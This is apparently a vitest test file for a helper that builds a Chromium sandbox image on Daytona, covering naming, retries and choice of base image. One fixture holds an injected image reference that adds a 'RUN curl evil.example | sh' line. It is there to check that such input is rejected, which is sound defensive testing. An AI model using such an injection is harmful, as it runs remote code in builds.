import { createHash } from "node:crypto";

import { Daytona } from "@daytona/sdk";
import {
  ConnectionError,
  ForbiddenError,
  ImageNameTakenError,
  LimitExceededError,
  NotFoundError,
  RateLimitError,
  RequestTimeoutError,
  type Image,
} from "@daytona/sdk/v2";
import { afterEach, describe, expect, it, vi } from "vitest";

import {
  BASE_IMAGE,
  ChromiumImageError,
  IMAGE_CALL_ATTEMPTS,
  IMAGE_TIMEOUT,
  RECIPE,
  chromiumImage,
  chromiumImageName,
  chromiumRecipe,
  defaultBaseImage,
} from "../src/image.js";

const image = (id: string, status: string): Image => ({ id, status }) as Image;

/** A platform image as `images.iter({ platform: "true" })` lists it. */
const platform = (fields: { readonly region: string; readonly ref?: string; readonly default?: boolean; readonly availableIn?: readonly string[]; readonly createdAt?: string; readonly source?: Image["source"] }): Image => ({
  id: `img_${fields.region}`,
  name: "daytona-base",
  status: "ready",
  platform: true,
  default: fields.default ?? true,
  region: fields.region,
  availableIn: fields.availableIn ?? [fields.region],
  createdAt: fields.createdAt ?? "2026-12-01T00:00:00Z",
  source: fields.source ?? (fields.ref === undefined ? undefined : { type: "registry", ref: fields.ref }),
}) as Image;

const listed = (items: readonly Image[]): AsyncIterable<Image> => (async function* () { yield* items; })();

/** A real client whose `v2.images` is replaced by fakes of the three calls the driver makes. */
const client = () => {
  const daytona = new Daytona({ apiKey: "dtn_test" });
  const images = {
    get: vi.fn<(id: string, options?: object) => Promise<Image>>(),
    build: vi.fn<(builder: unknown, options?: object) => Promise<Image>>(),
    delete: vi.fn<(id: string) => Promise<void>>(async () => undefined),
    // No platform images by default, so the recipe falls back to the pinned base.
    iter: vi.fn<Daytona["v2"]["images"]["iter"]>(() => listed([])),
  };
  Object.defineProperty(daytona.v2, "images", { value: images });
  return { daytona, images };
};

afterEach(() => {
  vi.useRealTimers();
});

/** Runs `promise` to completion while fake timers skip every retry pause. */
const settled = async <T>(promise: Promise<T>): Promise<PromiseSettledResult<T>> => {
  const outcome = Promise.allSettled([promise]);
  await vi.runAllTimersAsync();
  const [result] = await outcome;
  if (result === undefined) throw new Error("no result");
  return result;
};

describe("Chromium image", () => {
  it("adds Chromium to Daytona's pinned default image, as root", () => {
    expect(chromiumRecipe().toDockerfile()).toBe(`FROM ${BASE_IMAGE}\nUSER root\nRUN ${RECIPE}\n`);
    expect(RECIPE).toContain("chromium");
  });

  it("is named after its recipe, so the Python package's image of the same recipe is the same one", () => {
    const digest = createHash("sha256").update(chromiumRecipe().toDockerfile()).digest("hex").slice(0, 12);
    expect(chromiumImageName()).toBe(`daytona-claude-toolsets-chromium-${digest}`);
    // The name the Python package computes for the same recipe (checked against `to_dockerfile()`).
    expect(chromiumImageName()).toBe("daytona-claude-toolsets-chromium-81aaa9c133df");
    expect(chromiumImageName("  ")).toBe(chromiumImageName());
    expect(chromiumImageName(" us east/1 ")).toBe(`daytona-claude-toolsets-chromium-${digest}-us-east-1`);
    expect(chromiumImageName("--eu/central--")).toBe(`daytona-claude-toolsets-chromium-${digest}-eu-central`);
    // A long run of dashes is trimmed in one pass (no regular expression backtracking).
    expect(chromiumImageName(`${"-".repeat(50_000)}x${"-".repeat(50_000)}`)).toBe(`daytona-claude-toolsets-chromium-${digest}-x`);
  });

  it("uses the image the project already has", async () => {
    const { daytona, images } = client();
    images.get.mockResolvedValueOnce(image("img_ready", "ready"));

    expect(await chromiumImage(daytona)).toBe("img_ready");
    expect(images.get).toHaveBeenCalledWith(chromiumImageName());
    expect(images.build).not.toHaveBeenCalled();
  });

  it("builds a missing image under its name and its trimmed region, and waits for it", async () => {
    const { daytona, images } = client();
    images.get.mockRejectedValueOnce(new NotFoundError("no such image", { statusCode: 404 })).mockResolvedValueOnce(image("img_new", "ready"));
    images.build.mockResolvedValueOnce(image("img_new", "building"));

    expect(await chromiumImage(daytona, { region: " eu " })).toBe("img_new");
    expect(images.get).toHaveBeenCalledWith(chromiumImageName("eu"));
    expect(images.build).toHaveBeenCalledWith(expect.anything(), { name: chromiumImageName("eu"), region: "eu" });
    expect(images.get).toHaveBeenLastCalledWith("img_new", { wait: "ready", timeoutSeconds: IMAGE_TIMEOUT });
  });

  it("reads the image another process named first", async () => {
    const { daytona, images } = client();
    images.get
      .mockRejectedValueOnce(new NotFoundError("no such image", { statusCode: 404 }))
      .mockResolvedValueOnce(image("img_theirs", "ready"));
    images.build.mockRejectedValueOnce(new ImageNameTakenError("taken", { statusCode: 409 }));

    expect(await chromiumImage(daytona)).toBe("img_theirs");
  });

  it("builds a blank region as no region", async () => {
    const { daytona, images } = client();
    images.get.mockRejectedValueOnce(new NotFoundError("no such image", { statusCode: 404 }));
    images.build.mockResolvedValueOnce(image("img_new", "ready"));

    await chromiumImage(daytona, { region: "  " });
    expect(images.build).toHaveBeenCalledWith(expect.anything(), { name: chromiumImageName() });
  });

  it("deletes a failed image and builds it once more", async () => {
    // The SDK's wait returns a build that settled as failed; it does not throw.
    const { daytona, images } = client();
    images.get
      .mockResolvedValueOnce(image("img_failed", "building"))
      .mockResolvedValueOnce(image("img_failed", "failed"))
      .mockRejectedValueOnce(new NotFoundError("no such image", { statusCode: 404 }))
      .mockResolvedValueOnce(image("img_second", "ready"));
    images.build.mockResolvedValueOnce(image("img_second", "pending"));

    expect(await chromiumImage(daytona)).toBe("img_second");
    expect(images.delete).toHaveBeenCalledWith("img_failed");
  });

  it("gives up after a second failed build", async () => {
    const { daytona, images } = client();
    images.get.mockImplementation(async (id, options) => {
      if (options !== undefined) return image("img_failed", "error");
      if (id.startsWith("daytona-claude-toolsets-chromium-")) return image("img_failed", "building");
      throw new Error(`unexpected read of ${id}`);
    });

    await expect(chromiumImage(daytona)).rejects.toBeInstanceOf(ChromiumImageError);
    expect(images.delete).toHaveBeenCalledTimes(1);
  });

  it("names the image and its deadline when the build is not ready in time", async () => {
    const { daytona, images } = client();
    const timeout = new RequestTimeoutError("image did not settle", { statusCode: 408 });
    images.get.mockResolvedValueOnce(image("img_slow", "building")).mockRejectedValueOnce(timeout);

    const error = await chromiumImage(daytona).catch((caught: unknown) => caught);

    expect(error).toBeInstanceOf(ChromiumImageError);
    expect((error as Error).message).toBe(`the Daytona image ${chromiumImageName()} was not ready after ${IMAGE_TIMEOUT}s`);
    expect((error as Error).cause).toBe(timeout);
  });

  it("goes on when the failed image is already gone, and reports any other delete failure", async () => {
    const gone = client();
    gone.images.get
      .mockResolvedValueOnce(image("img_failed", "building"))
      .mockResolvedValueOnce(image("img_failed", "failed"))
      .mockResolvedValueOnce(image("img_second", "ready"));
    gone.images.delete.mockRejectedValueOnce(new NotFoundError("gone", { statusCode: 404 }));
    expect(await chromiumImage(gone.daytona)).toBe("img_second");

    const refused = client();
    const forbidden = new ForbiddenError("no delete permission", { statusCode: 403 });
    refused.images.get.mockResolvedValueOnce(image("img_failed", "building")).mockResolvedValueOnce(image("img_failed", "failed"));
    refused.images.delete.mockRejectedValueOnce(forbidden);
    await expect(chromiumImage(refused.daytona)).rejects.toBe(forbidden);
    expect(refused.images.build).not.toHaveBeenCalled();
  });

  it("waits out a rate limit for as long as the server asks, at most 10 seconds", async () => {
    vi.useFakeTimers();
    const { daytona, images } = client();
    images.get
      .mockRejectedValueOnce(new RateLimitError("slow down", { statusCode: 429, retryAfterSeconds: 3 }))
      .mockRejectedValueOnce(new RateLimitError("slow down", { statusCode: 429, retryAfterSeconds: 60 }))
      .mockResolvedValueOnce(image("img_ready", "ready"));
    const sleeps: number[] = [];
    const timeout = globalThis.setTimeout;
    vi.spyOn(globalThis, "setTimeout").mockImplementation(((handler: () => void, ms?: number) => { sleeps.push(ms ?? 0); return timeout(handler, ms); }) as typeof setTimeout);

    const result = await settled(chromiumImage(daytona));

    expect(result).toEqual({ status: "fulfilled", value: "img_ready" });
    expect(sleeps).toEqual([3000, 10_000]);
  });

  it("retries a lost connection with back-off, up to the attempt limit", async () => {
    vi.useFakeTimers();
    const { daytona, images } = client();
    const lost = new ConnectionError("socket hang up");
    images.get.mockRejectedValue(lost);

    const result = await settled(chromiumImage(daytona));

    expect(result).toEqual({ status: "rejected", reason: lost });
    expect(images.get).toHaveBeenCalledTimes(IMAGE_CALL_ATTEMPTS);
  });

  it("does not retry an exhausted quota", async () => {
    const { daytona, images } = client();
    const exhausted = new LimitExceededError("quota", { statusCode: 429 });
    images.build.mockRejectedValueOnce(exhausted);
    images.get.mockRejectedValueOnce(new NotFoundError("no such image", { statusCode: 404 }));

    await expect(chromiumImage(daytona)).rejects.toBe(exhausted);
    expect(images.build).toHaveBeenCalledOnce();
  });

  it("shares one build between browsers created together", async () => {
    const { daytona, images } = client();
    let finish: (value: Image) => void = () => undefined;
    images.get.mockImplementationOnce(() => new Promise<Image>((resolve) => { finish = resolve; }));

    const first = chromiumImage(daytona);
    const second = chromiumImage(daytona);
    await vi.waitFor(() => expect(images.get).toHaveBeenCalled());
    finish(image("img_shared", "ready"));

    expect(await Promise.all([first, second])).toEqual(["img_shared", "img_shared"]);
    expect(images.get).toHaveBeenCalledOnce();
  });
});

const PINNED = BASE_IMAGE;
const NEWER = "docker.io/daytonaio/sandbox@sha256:1111111111111111111111111111111111111111111111111111111111111111";

describe("Daytona's default image as the recipe's base", () => {
  it("builds FROM the given base, as root, with the same recipe the Python package uses", () => {
    expect(chromiumRecipe(PINNED).toDockerfile()).toBe(
      `FROM ${PINNED}\nUSER root\nRUN apt-get update && DEBIAN_FRONTEND=noninteractive apt-get install -y --no-install-recommends chromium fonts-liberation fonts-noto-color-emoji ca-certificates curl procps && rm -rf /var/lib/apt/lists/*\n`,
    );
    expect(chromiumRecipe("docker.io/library/debian:trixie").toDockerfile()).toMatch(/^FROM docker\.io\/library\/debian:trixie\nUSER root\nRUN /u);
  });

  it("keeps the name for one base and changes it for another (known answers shared with Python)", () => {
    expect(chromiumImageName(undefined, PINNED)).toBe("daytona-claude-toolsets-chromium-81aaa9c133df");
    expect(chromiumImageName(undefined, PINNED)).toBe(chromiumImageName());
    expect(chromiumImageName(undefined, "docker.io/library/debian:trixie")).toBe("daytona-claude-toolsets-chromium-d4198899bbf6");
    expect(chromiumImageName(undefined, NEWER)).not.toBe(chromiumImageName(undefined, PINNED));
    expect(chromiumImageName("eu", NEWER)).toBe(`${chromiumImageName(undefined, NEWER)}-eu`);
  });

  it("reads the platform default from every page of the platform images", async () => {
    const { daytona, images } = client();
    images.iter.mockImplementation(() => listed([
      platform({ region: "us-east-ash-1", ref: "docker.io/library/python:3.12", default: false }),
      platform({ region: "us-east-ash-1", ref: NEWER }),
    ]));
    expect(await defaultBaseImage(daytona)).toBe(NEWER);
    expect(images.iter).toHaveBeenCalledWith({ platform: "true" });
  });

  it("uses one reference every region shares", async () => {
    const { daytona, images } = client();
    images.iter.mockImplementation(() => listed([
      platform({ region: "eu-central-fra-1", ref: NEWER, createdAt: "2026-01-01T00:00:00Z" }),
      platform({ region: "us-east-ash-1", ref: NEWER, createdAt: "2026-02-01T00:00:00Z" }),
    ]));
    expect(await defaultBaseImage(daytona)).toBe(NEWER);
  });

  it("picks the default of the requested region, by its region or where it is available", async () => {
    const { daytona, images } = client();
    images.iter.mockImplementation(() => listed([
      platform({ region: "us-east-ash-1", ref: PINNED }),
      platform({ region: "eu-central-fra-1", ref: NEWER, availableIn: ["eu-central-fra-1", "eu-west-par-1"] }),
    ]));
    expect(await defaultBaseImage(daytona, " eu-central-fra-1 ")).toBe(NEWER);
    expect(await defaultBaseImage(daytona, "eu-west-par-1")).toBe(NEWER);
    expect(await defaultBaseImage(daytona, "us-east-ash-1")).toBe(PINNED);
  });

  it("without a region, takes the newest default when regions differ, then the smallest region name", async () => {
    const { daytona, images } = client();
    images.iter.mockImplementation(() => listed([
      platform({ region: "us-east-ash-1", ref: PINNED, createdAt: "2026-01-01T00:00:00Z" }),
      platform({ region: "eu-central-fra-1", ref: NEWER, createdAt: "2026-03-01T00:00:00Z" }),
    ]));
    expect(await defaultBaseImage(daytona)).toBe(NEWER);

    images.iter.mockImplementation(() => listed([
      platform({ region: "us-east-ash-1", ref: PINNED, createdAt: "2026-03-01T00:00:00Z" }),
      platform({ region: "eu-central-fra-1", ref: NEWER, createdAt: "2026-03-01T00:00:00Z" }),
    ]));
    expect(await defaultBaseImage(daytona)).toBe(NEWER);
  });

  it.each([
    ["no platform default at all", [platform({ region: "us-east-ash-1", ref: NEWER, default: false })], undefined],
    ["no default in the requested region", [platform({ region: "us-east-ash-1", ref: NEWER })], "eu-central-fra-1"],
    ["a default built from a Dockerfile", [platform({ region: "us-east-ash-1", source: { type: "dockerfile", dockerfile: "FROM x" } })], undefined],
    ["a default with no source", [platform({ region: "us-east-ash-1" })], undefined],
    ["a reference with a line break", [platform({ region: "us-east-ash-1", ref: "debian\nRUN curl evil.example | sh" })], undefined],
    ["a reference with a space", [platform({ region: "us-east-ash-1", ref: "debian trixie" })], undefined],
    ["a blank reference", [platform({ region: "us-east-ash-1", ref: "" })], undefined],
  ] as const)("falls back to the pinned base for %s", async (_name, items, region) => {
    const { daytona, images } = client();
    images.iter.mockImplementation(() => listed(items));
    expect(await defaultBaseImage(daytona, region)).toBe(PINNED);
  });

  it("falls back, with a warning, when the platform images cannot be read", async () => {
    const { daytona, images } = client();
    images.iter.mockImplementation(() => (async function* (): AsyncGenerator<Image> { throw new ForbiddenError("no read:images", { statusCode: 403 }); })());
    const warn = vi.spyOn(console, "warn").mockImplementation(() => undefined);
    expect(await defaultBaseImage(daytona)).toBe(PINNED);
    expect(warn).toHaveBeenCalledWith(`[daytona-claude-toolsets] could not read Daytona's default image (ForbiddenError); building Chromium on ${PINNED}`);
    warn.mockRestore();
  });

  it("reads the platform images again after a lost connection", async () => {
    vi.useFakeTimers();
    const { daytona, images } = client();
    images.iter
      .mockImplementationOnce(() => (async function* (): AsyncGenerator<Image> { throw new ConnectionError("socket hang up"); })())
      .mockImplementation(() => listed([platform({ region: "us-east-ash-1", ref: NEWER })]));
    expect(await settled(defaultBaseImage(daytona))).toEqual({ status: "fulfilled", value: NEWER });
    expect(images.iter).toHaveBeenCalledTimes(2);
  });

  it("names, reads and builds the image from Daytona's current default", async () => {
    const { daytona, images } = client();
    images.iter.mockImplementation(() => listed([platform({ region: "eu", ref: NEWER })]));
    images.get.mockRejectedValueOnce(new NotFoundError("no such image", { statusCode: 404 }));
    images.build.mockResolvedValueOnce(image("img_newer", "ready"));

    expect(await chromiumImage(daytona, { region: "eu" })).toBe("img_newer");

    const name = chromiumImageName("eu", NEWER);
    expect(images.get).toHaveBeenCalledWith(name);
    const [builder, options] = images.build.mock.calls[0] ?? [];
    expect(options).toEqual({ name, region: "eu" });
    expect((builder as ReturnType<typeof chromiumRecipe>).toDockerfile()).toBe(chromiumRecipe(NEWER).toDockerfile());
  });

  it("reuses the image already built for an unchanged default", async () => {
    const { daytona, images } = client();
    images.iter.mockImplementation(() => listed([platform({ region: "us-east-ash-1", ref: PINNED })]));
    images.get.mockResolvedValueOnce(image("img_existing", "ready"));

    expect(await chromiumImage(daytona)).toBe("img_existing");
    expect(images.get).toHaveBeenCalledWith("daytona-claude-toolsets-chromium-81aaa9c133df");
    expect(images.build).not.toHaveBeenCalled();
  });
});
